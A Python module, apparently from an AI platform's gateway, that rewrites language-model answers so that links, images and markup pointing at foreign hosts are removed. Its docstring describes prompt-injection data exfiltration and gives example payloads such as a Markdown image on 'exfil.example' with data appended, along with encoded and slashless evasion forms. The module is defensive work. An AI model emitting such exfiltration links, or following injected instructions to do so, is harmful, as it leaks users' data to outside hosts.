"""Model output is data: no address outside the installation leaves the gateway (PLT-60).

An answer of a language model can carry what an injected instruction asked
for: a link or an image on a foreign host with the content appended
(``![x](https://exfil.example/p.png?d=...)``). Studio renders model text as
text, the app frame's CSP refuses foreign images and ``ui.openLink`` asks the
tenant's link policy, but an app built from code could still turn the answer
into markup or a link. So the gateway rewrites every answer before the app
receives it (OWASP LLM05, PLT-60 (3); ADR-0082).

**Markup is read by structure, not by patterns.** A tokenizer
(:class:`html.parser.HTMLParser`, with raw text elements such as ``script``,
``style``, ``title`` and ``textarea`` tokenized like any other content) splits
the answer into tags, comments and text. The answer the app receives holds no
markup the filter did not write itself:

* a start or end tag of an allowed element (formatting, lists, tables, ``a``
  and ``img``) is written anew from its parsed name and the allowed
  attributes only (``title``, ``lang``, ``dir``; ``href`` on ``a``; ``src``,
  ``alt``, ``width``, ``height`` on ``img``; table spans, list start), with
  escaped values: no ``style``, no event handler, no ``srcset``;
* a tag with a URL attribute (``href``, ``src``, ``srcset``, ``action``,
  ``formaction``, ``xlink:href``, ``poster``, ``data``, ``ping``, ...) that
  does not resolve to an own host becomes the placeholder;
* any other tag stays as text, comments, declarations and processing
  instructions are dropped, and in every piece of text a ``<`` before a
  letter, ``/``, ``!`` or ``?`` gets a space after it. So neither a browser
  nor a Markdown renderer can open a tag, a comment or an autolink in it:
  not from an unterminated tag at the end, a raw text element or a comment
  that the tokenizer and a browser end in different places, and not when the
  app appends markup of its own.

A URL attribute is resolved the way a browser does it
(:func:`url_is_own`): leading and trailing C0 controls and spaces are
stripped, every ASCII tab, LF and CR is removed, ``\\`` counts as ``/``, and
the value is own only as a path, query or fragment on the app's own origin or
as ``http(s)://`` with an own host (or a subdomain), no user part and an
ASCII host after percent-decoding. Character references in attribute values
are decoded by the tokenizer, exactly once, as by a browser.

**Text is filtered for what a Markdown renderer links** (link and image
destinations, reference definitions, autolinks, bare addresses). Removed:
anything with a scheme followed by a slash or backslash (two for a one-letter
scheme, so a drive letter such as ``C:/Daten`` stays), any run of two or
more slashes or backslashes before a host (``//host``, ``\\\\host``,
``/\\/host``: a browser skips the whole run), network schemes followed by
anything at all
(``http:exfil.example``), schemes that run or carry content (``javascript:``,
``data:``, ``vbscript:``, ``file:``, ``blob:``, ``mailto:``) followed by
something other than a space (so the words "Data:" and "File:" stay), bare
``www.`` hosts and a bare host name followed by a path, port, query or
fragment (``exfil.example/c?d=``). Kept: ``http(s)`` addresses on an own host
or one of its subdomains written plainly with ``//``, paths (``/run/app``), and
plain words with a dot (``rechnung.pdf``, ``v1.2``). A look-alike host such as
``papaia.localhost.evil.example`` is foreign. Markdown decodes character
references in a link destination and the URL parser drops tab, LF and CR, so
the patterns run on a decoded copy (character references and percent escapes,
up to ``_DECODE_ROUNDS`` layers), on copies with Markdown backslash escapes
undone before and after decoding (``https\\://`` and ``\\/\\/host`` are links
there), and once more on a copy without the tabs, LFs and CRs a renderer could
hand to the URL parser; each match is removed from the
original text through a map from every decoded character to its source span.
"""

from __future__ import annotations

import html
import html.entities
import re
from collections.abc import Sequence
from html.parser import HTMLParser
from typing import Final
from urllib.parse import unquote, urlsplit

__all__ = [
    "REMOVED",
    "find_addresses",
    "is_own_address",
    "scrub_addresses",
    "url_is_own",
]

#: Replacement text per language (German for ``de*``, English otherwise).
REMOVED: Final[dict[str, str]] = {"de": "[Adresse entfernt]", "en": "[address removed]"}

_LABEL: Final = r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,62}[A-Za-z0-9])?"
_HOST: Final = rf"(?:\[[0-9A-Fa-f:.]+\]|{_LABEL}(?:\.{_LABEL})*)"
#: The rest of an address; one level of balanced parentheses belongs to it.
_TAIL: Final = r"(?:[^\s<>\"'`()\[\]]|\([^\s()<>]*\))*"
#: After a bare host: a path, or a port, query or fragment that holds something.
_BARE_TAIL: Final = rf"(?:(?::\d{{1,5}})?/{_TAIL}|:\d{{1,5}}|[?#][^\s<>\"'`)\]]+)"
#: ``:`` and ``/`` or ``\\`` (encoded forms are decoded before matching).
_COLON: Final = r":"
_SLASH: Final = r"[/\\]"
#: Schemes a browser sends to the network; any text after the colon makes an address.
_NETWORK: Final = r"(?i:https?|ftps?|sftp|wss?|gopher|news|nntp|irc|ircs|ssh|git|smb|ldaps?|telnet)"
#: Schemes that execute or carry content.
_INLINE: Final = r"(?i:javascript|data|vbscript|file|blob|mailto)"
_PATTERN: Final = re.compile(
    "|".join(
        (
            # scheme:/..., scheme:\\... in any case and encoding; a one-letter
            # scheme (a drive letter) needs two slashes
            rf"(?P<scheme>[A-Za-z](?:[A-Za-z0-9+.-]{{1,31}}{_COLON}{_SLASH}|{_COLON}{_SLASH}{{2}})"
            rf"{_SLASH}*(?:[^\s@/\\]*@)?(?:\[[0-9A-Fa-f:.]+\])?{_TAIL})",
            # network schemes without slashes (http:exfil.example) and content
            # schemes, followed by something (the word "Data:" before a space stays)
            rf"(?P<inline>(?<![A-Za-z0-9+.-])(?:{_NETWORK}|{_INLINE}){_COLON}(?=[^\s<>\"'`]){_TAIL})",
            # network-path reference: a run of two or more slashes or
            # backslashes before a host (//host, \\\\host, /\\/host, ///host); a
            # browser skips the whole run (not the end of a scheme)
            rf"(?P<relative>(?<![A-Za-z0-9:/\\])(?:{_SLASH}){{2,}}{_HOST}{_TAIL})",
            # www.host...
            rf"(?P<www>(?<![\w.@/])(?i:www)\.{_HOST}{_TAIL})",
            # bare host with a path, port, query or fragment: exfil.example/c?d=1
            rf"(?P<bare>(?<![\w.@/:\\-]){_HOST}\.[A-Za-z]{{2,24}}\.?{_BARE_TAIL})",
        )
    )
)

#: The only form an own address may take: ``http(s)://`` written plainly.
_PLAIN_WEB: Final = re.compile(r"(?i:https?)://[^/\\]")


def _own_host(host: str, own_hosts: Sequence[str]) -> bool:
    host = host.lower().rstrip(".")
    return bool(host) and any(
        host == own.lower() or host.endswith("." + own.lower()) for own in own_hosts if own
    )


def is_own_address(address: str, own_hosts: Sequence[str]) -> bool:
    """``True`` for an ``http(s)://`` address on an own host (or subdomain) with no user part.

    Only the plain form counts: an address with a backslash, a character
    reference or percent-encoded separators, a tab, LF or CR, or without ``//``,
    is foreign.
    """
    if any(c in address for c in "\\\t\n\r") or not _PLAIN_WEB.match(address):
        return False
    try:
        parts = urlsplit(address)
        host = parts.hostname or ""
    except ValueError:
        return False
    if parts.scheme.lower() not in ("http", "https") or any(c in parts.netloc for c in "@&%;"):
        return False
    return _own_host(host, own_hosts)


#: Layers of encoding the filter undoes; each layer is one pass of
#: character-reference and percent decoding (a renderer decodes one or two).
_DECODE_ROUNDS: Final = 4
#: A character reference as HTML reads it (the semicolon is optional for
#: numeric references and for the legacy named ones) or a percent escape.
_ENCODED: Final = re.compile(
    r"&(?:#[0-9]+;?|#[xX][0-9A-Fa-f]+;?|[A-Za-z][A-Za-z0-9]{0,31};?)|%[0-9A-Fa-f]{2}"
)
_ENTITIES: Final = html.entities.html5
#: Percent escapes above ASCII stay: a UTF-8 byte names no scheme, colon or slash.
_ASCII_END: Final = 0x80


def _decode_reference(token: str) -> tuple[str, int] | None:
    """The text a reference or escape at the start of ``token`` stands for, and its length."""
    if token[0] == "%":
        value = int(token[1:3], 16)
        return (chr(value), 3) if value < _ASCII_END else None
    if token[1] == "#":
        return html.unescape(token), len(token)
    name = token[1:]
    # The longest known name, as HTML does (``&ampx`` is ``&`` and ``x``).
    for end in range(len(name), 0, -1):
        if name[:end] in _ENTITIES:
            return _ENTITIES[name[:end]], end + 1
    return None


def _decode_once(text: str, spans: list[tuple[int, int]]) -> tuple[str, list[tuple[int, int]]]:
    """``text`` with one layer of encoding undone, and the original span of each character."""
    out: list[str] = []
    out_spans: list[tuple[int, int]] = []
    position = 0
    for match in _ENCODED.finditer(text):
        decoded = _decode_reference(match.group(0))
        if decoded is None:
            continue
        value, length = decoded
        start, end = match.start(), match.start() + length
        out.append(text[position:start])
        out_spans.extend(spans[position:start])
        span = (spans[start][0], spans[end - 1][1])
        out.append(value)
        out_spans.extend([span] * len(value))
        position = end
    out.append(text[position:])
    out_spans.extend(spans[position:])
    return "".join(out), out_spans


def _decoded(text: str, spans: list[tuple[int, int]]) -> tuple[str, list[tuple[int, int]]]:
    """``text`` as a renderer reads it, and the original span of each of its characters."""
    for _ in range(_DECODE_ROUNDS):
        if "&" not in text and "%" not in text:
            break
        decoded, spans = _decode_once(text, spans)
        if decoded == text:
            break
        text = decoded
    return text, spans


#: A CommonMark backslash escape: a backslash before ASCII punctuation.
_MARKDOWN_ESCAPE: Final = re.compile(r"\\[!-/:-@\[-`{-~]")


def _markdown_unescaped(
    text: str, spans: list[tuple[int, int]]
) -> tuple[str, list[tuple[int, int]]]:
    """``text`` with Markdown backslash escapes undone (``\\/`` is ``/``), and source spans."""
    if "\\" not in text:
        return text, spans
    out: list[str] = []
    out_spans: list[tuple[int, int]] = []
    position = 0
    for match in _MARKDOWN_ESCAPE.finditer(text):
        start = match.start()
        out.append(text[position:start])
        out_spans.extend(spans[position:start])
        out.append(text[start + 1])
        out_spans.append((spans[start][0], spans[start + 1][1]))
        position = match.end()
    out.append(text[position:])
    out_spans.extend(spans[position:])
    return "".join(out), out_spans


def _readings(text: str) -> list[tuple[str, list[tuple[int, int]]]]:
    """``text`` as a renderer may read it, each with the source span of every character.

    CommonMark undoes backslash escapes and character references in one pass
    over a link destination; a renderer may also decode once more or hand an
    escaped form on. So the patterns see the decoded text, the decoded text
    without escapes and the unescaped text decoded.
    """
    identity = [(i, i + 1) for i in range(len(text))]
    decoded, spans = _decoded(text, identity)
    readings = [(decoded, spans)]
    if "\\" in text:
        readings.append(_markdown_unescaped(decoded, spans))
        readings.append(_decoded(*_markdown_unescaped(text, identity)))
    return readings


#: Characters the URL parser removes from anywhere in a URL.
_URL_IGNORED: Final = frozenset("\t\n\r")


def _ignorable(decoded: str, spans: list[tuple[int, int]], index: int, in_tag: bool) -> bool:
    """Whether a renderer may hand the tab, LF or CR at ``index`` to the URL parser."""
    encoded = spans[index][1] - spans[index][0] > 1
    return encoded or decoded[index] == "\t" or in_tag


def _without_url_ignored(
    decoded: str, spans: list[tuple[int, int]]
) -> tuple[str, list[tuple[int, int]]]:
    """``decoded`` without the tabs, LFs and CRs the URL parser would drop (see module doc)."""
    out: list[str] = []
    out_spans: list[tuple[int, int]] = []
    in_tag = False
    index, length = 0, len(decoded)
    while index < length:
        char = decoded[index]
        if char not in _URL_IGNORED:
            if char == "<":
                in_tag = True
            elif char == ">":
                in_tag = False
            out.append(char)
            out_spans.append(spans[index])
            index += 1
            continue
        end = index
        while end < length and decoded[end] in _URL_IGNORED:
            end += 1
        between_words = (
            index > 0
            and end < length
            and not decoded[index - 1].isspace()
            and not decoded[end].isspace()
        )
        if not (
            between_words and all(_ignorable(decoded, spans, i, in_tag) for i in range(index, end))
        ):
            out.append(decoded[index:end])
            out_spans.extend(spans[index:end])
        index = end
    return "".join(out), out_spans


def _pattern_spans(decoded: str, spans: list[tuple[int, int]]) -> list[tuple[int, int, str]]:
    """Original spans of the pattern matches in ``decoded``."""
    return [
        (spans[m.start()][0], spans[m.end() - 1][1], m.lastgroup or "")
        for m in _PATTERN.finditer(decoded)
    ]


def _matches(text: str) -> list[tuple[int, int, str | None]]:
    """Original spans of every address in ``text`` and the pattern that found it."""
    candidates: set[tuple[int, int, str]] = set()
    for decoded, spans in _readings(text):
        candidates.update(_pattern_spans(decoded, spans))
        joined, joined_spans = _without_url_ignored(decoded, spans)
        if joined != decoded:
            candidates.update(_pattern_spans(joined, joined_spans))
    found: list[tuple[int, int, str | None]] = []
    for start, end, name in sorted(candidates):
        if found and start < found[-1][1]:
            # Two matches overlap (inside one reference, or one of them seen
            # only without tab, LF and CR): remove both as one.
            previous = found.pop()
            found.append((previous[0], max(end, previous[1]), None))
        else:
            found.append((start, end, name))
    return found


def find_addresses(text: str) -> list[str]:
    """Every address in ``text`` in the forms this module removes, as written."""
    return [text[start:end] for start, end, _ in _matches(text)]


def _scrub_text(text: str, own_hosts: Sequence[str], placeholder: str) -> tuple[str, int]:
    """``text`` without the addresses a Markdown renderer would link, and their number."""
    removed = 0
    parts: list[str] = []
    position = 0
    for start, end, group in _matches(text):
        if group == "scheme" and is_own_address(text[start:end], own_hosts):
            continue
        parts += [text[position:start], placeholder]
        position = end
        removed += 1
    parts.append(text[position:])
    return "".join(parts), removed


# ---------------------------------------------------------------------------
# Markup (structural)
# ---------------------------------------------------------------------------

#: Attributes every allowed element keeps.
_GLOBAL_ATTRIBUTES: Final = frozenset({"title", "lang", "dir"})
#: Allowed elements and the attributes each keeps beyond the global ones.
_ALLOWED: Final[dict[str, frozenset[str]]] = {
    **{
        name: frozenset()
        for name in [
            "abbr",
            "b",
            "blockquote",
            "br",
            "caption",
            "code",
            "dd",
            "del",
            "details",
            "div",
            "dl",
            "dt",
            "em",
            "h1",
            "h2",
            "h3",
            "h4",
            "h5",
            "h6",
            "hr",
            "i",
            "ins",
            "kbd",
            "li",
            "mark",
            "p",
            "pre",
            "s",
            "samp",
            "small",
            "span",
            "strong",
            "sub",
            "summary",
            "sup",
            "table",
            "tbody",
            "tfoot",
            "thead",
            "tr",
            "u",
            "ul",
            "var",
        ]
    },
    "a": frozenset({"href"}),
    "img": frozenset({"src", "alt", "width", "height"}),
    "ol": frozenset({"start"}),
    "td": frozenset({"colspan", "rowspan"}),
    "th": frozenset({"colspan", "rowspan"}),
}
#: Attributes a browser resolves as a URL (to load, navigate, submit or ping).
_URL_ATTRIBUTES: Final = frozenset(
    {
        "action",
        "archive",
        "background",
        "cite",
        "codebase",
        "data",
        "dynsrc",
        "formaction",
        "href",
        "icon",
        "imagesrcset",
        "itemtype",
        "longdesc",
        "lowsrc",
        "manifest",
        "ping",
        "poster",
        "profile",
        "src",
        "srcset",
        "usemap",
        "xlink:href",
        "xml:base",
    }
)
#: Attributes holding a list of URLs separated by white space (and commas).
_URL_LIST_ATTRIBUTES: Final = frozenset({"srcset", "imagesrcset", "ping", "archive"})
#: Leading and trailing characters a URL parser strips: C0 controls and space.
_C0_AND_SPACE: Final = "".join(chr(c) for c in range(0x21))
_URL_REMOVED: Final = {ord("\t"): None, ord("\n"): None, ord("\r"): None}
_SCHEME: Final = re.compile(r"[A-Za-z][A-Za-z0-9+.-]*:")
_PORT: Final = re.compile(r":[0-9]*\Z")
_ASCII_HOST: Final = re.compile(r"[A-Za-z0-9.-]+")
#: ``<`` that would open a tag, an end tag, a comment, a declaration or a
#: processing instruction in HTML, or an autolink in Markdown.
_TAG_OPEN: Final = re.compile(r"<(?=[A-Za-z!/?])")


def url_is_own(url: str, own_hosts: Sequence[str]) -> bool:
    """Whether a browser resolves ``url`` (from an app page) to the installation.

    Paths, queries and fragments stay on the app's own origin. An absolute
    address counts only as ``http(s)://`` (``\\`` read as ``/``) with an own
    host or subdomain, no user part and an ASCII host after percent-decoding;
    every other scheme, ``http:host`` without the slashes and an IP literal
    are foreign. Tab, LF and CR anywhere and C0 controls and spaces at either
    end are ignored first, as the URL parser does.
    """
    url = url.strip(_C0_AND_SPACE).translate(_URL_REMOVED)
    scheme = _SCHEME.match(url)
    if scheme is not None:
        if scheme.group(0)[:-1].lower() not in ("http", "https"):
            return False
        rest = url[scheme.end() :].replace("\\", "/")
        if not rest.startswith("//"):
            return False
    else:
        rest = url.replace("\\", "/")
        if not rest.startswith("//"):
            return True
    authority = re.split(r"[/?#]", rest.lstrip("/"), maxsplit=1)[0]
    if "@" in authority or authority.startswith("["):
        return False
    host = unquote(_PORT.sub("", authority))
    return bool(_ASCII_HOST.fullmatch(host)) and _own_host(host, own_hosts)


def _attribute_is_own(name: str, value: str | None, own_hosts: Sequence[str]) -> bool:
    if value is None:
        return True
    if name in _URL_LIST_ATTRIBUTES:
        # A browser takes each URL up to white space and drops commas around
        # it; every such piece (descriptors included) has to be own.
        return all(
            url_is_own(piece.strip(","), own_hosts) for piece in value.split() if piece.strip(",")
        )
    return url_is_own(value, own_hosts)


class _Tokens(HTMLParser):
    """The answer as tokens with their source spans; no raw text elements."""

    def __init__(self, text: str) -> None:
        super().__init__(convert_charrefs=False)
        self._line_starts = [0] + [i + 1 for i, c in enumerate(text) if c == "\n"]
        #: (start offset, kind, tag, attributes)
        self.tokens: list[tuple[int, str, str, list[tuple[str, str | None]]]] = []
        self.feed(text)
        self.close()
        #: Where the tokenizer stopped; anything after it is an unfinished tag.
        self.end = self._offset()

    def _offset(self) -> int:
        line, column = self.getpos()
        return self._line_starts[line - 1] + column

    def _add(
        self, kind: str, tag: str = "", attrs: list[tuple[str, str | None]] | None = None
    ) -> None:
        self.tokens.append((self._offset(), kind, tag, attrs or []))

    def set_cdata_mode(self, elem: str, *, escapable: bool = False) -> None:
        """Tokenize ``script``, ``style``, ``title``, ``textarea`` ... content as markup.

        Their content is text in a browser too, but the tags around it may be
        dropped below, and then a browser reads it as markup.
        """

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self._add("start", tag, attrs)

    def handle_startendtag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self._add("start", tag, attrs)

    def handle_endtag(self, tag: str) -> None:
        self._add("end", tag)

    def handle_data(self, data: str) -> None:
        self._add("text")

    def handle_entityref(self, name: str) -> None:
        self._add("text")

    def handle_charref(self, name: str) -> None:
        self._add("text")

    def handle_comment(self, data: str) -> None:
        self._add("drop")

    def handle_decl(self, decl: str) -> None:
        self._add("drop")

    def handle_pi(self, data: str) -> None:
        self._add("drop")

    def unknown_decl(self, data: str) -> None:
        self._add("drop")


def _token_spans(
    tokens: _Tokens,
) -> list[tuple[int, int, str, str, list[tuple[str, str | None]]]]:
    """Each token with its source span; a token ends where the next one starts."""
    starts = [token[0] for token in tokens.tokens] + [tokens.end]
    if starts != sorted(starts):  # pragma: no cover - positions always move forward
        raise ValueError("token positions out of order")
    return [
        (start, stop, kind, tag, attrs)
        for (start, kind, tag, attrs), stop in zip(tokens.tokens, starts[1:], strict=True)
    ]


def _start_tag(tag: str, attrs: list[tuple[str, str | None]]) -> str:
    """An allowed start tag written anew: allowed attributes, first of each, escaped."""
    allowed = _GLOBAL_ATTRIBUTES | _ALLOWED[tag]
    seen: set[str] = set()
    parts = [tag]
    for name, value in attrs:
        if name in allowed and name not in seen:
            seen.add(name)
            parts.append(f'{name}="{html.escape(value or "", quote=True)}"')
    return f"<{' '.join(parts)}>"


def scrub_addresses(
    text: str, own_hosts: Sequence[str], *, language: str | None = None
) -> tuple[str, int]:
    """``text`` without foreign addresses or foreign markup, and how many were removed."""
    placeholder = REMOVED["de" if (language or "").lower().startswith("de") else "en"]
    try:
        tokens = _Tokens(text)
        spans = _token_spans(tokens)
    except (AssertionError, ValueError, IndexError):  # pragma: no cover - tokenizer gave up
        # Without tokens the whole answer is text: no tag survives in it.
        spans, end = [], 0
    else:
        end = tokens.end
    out: list[str] = []
    pending: list[str] = []
    removed = 0

    def flush() -> None:
        nonlocal removed
        if pending:
            scrubbed, count = _scrub_text("".join(pending), own_hosts, placeholder)
            out.append(_TAG_OPEN.sub("< ", scrubbed))
            removed += count
            pending.clear()

    for start, stop, kind, tag, attrs in spans:
        if kind == "text":
            pending.append(text[start:stop])
        elif kind == "drop":
            continue
        elif kind == "start" and any(
            name in _URL_ATTRIBUTES and not _attribute_is_own(name, value, own_hosts)
            for name, value in attrs
        ):
            flush()
            out.append(placeholder)
            removed += 1
        elif tag in _ALLOWED:
            flush()
            out.append(_start_tag(tag, attrs) if kind == "start" else f"</{tag}>")
        else:
            pending.append(text[start:stop])
    pending.append(text[end:])
    flush()
    return "".join(out), removed
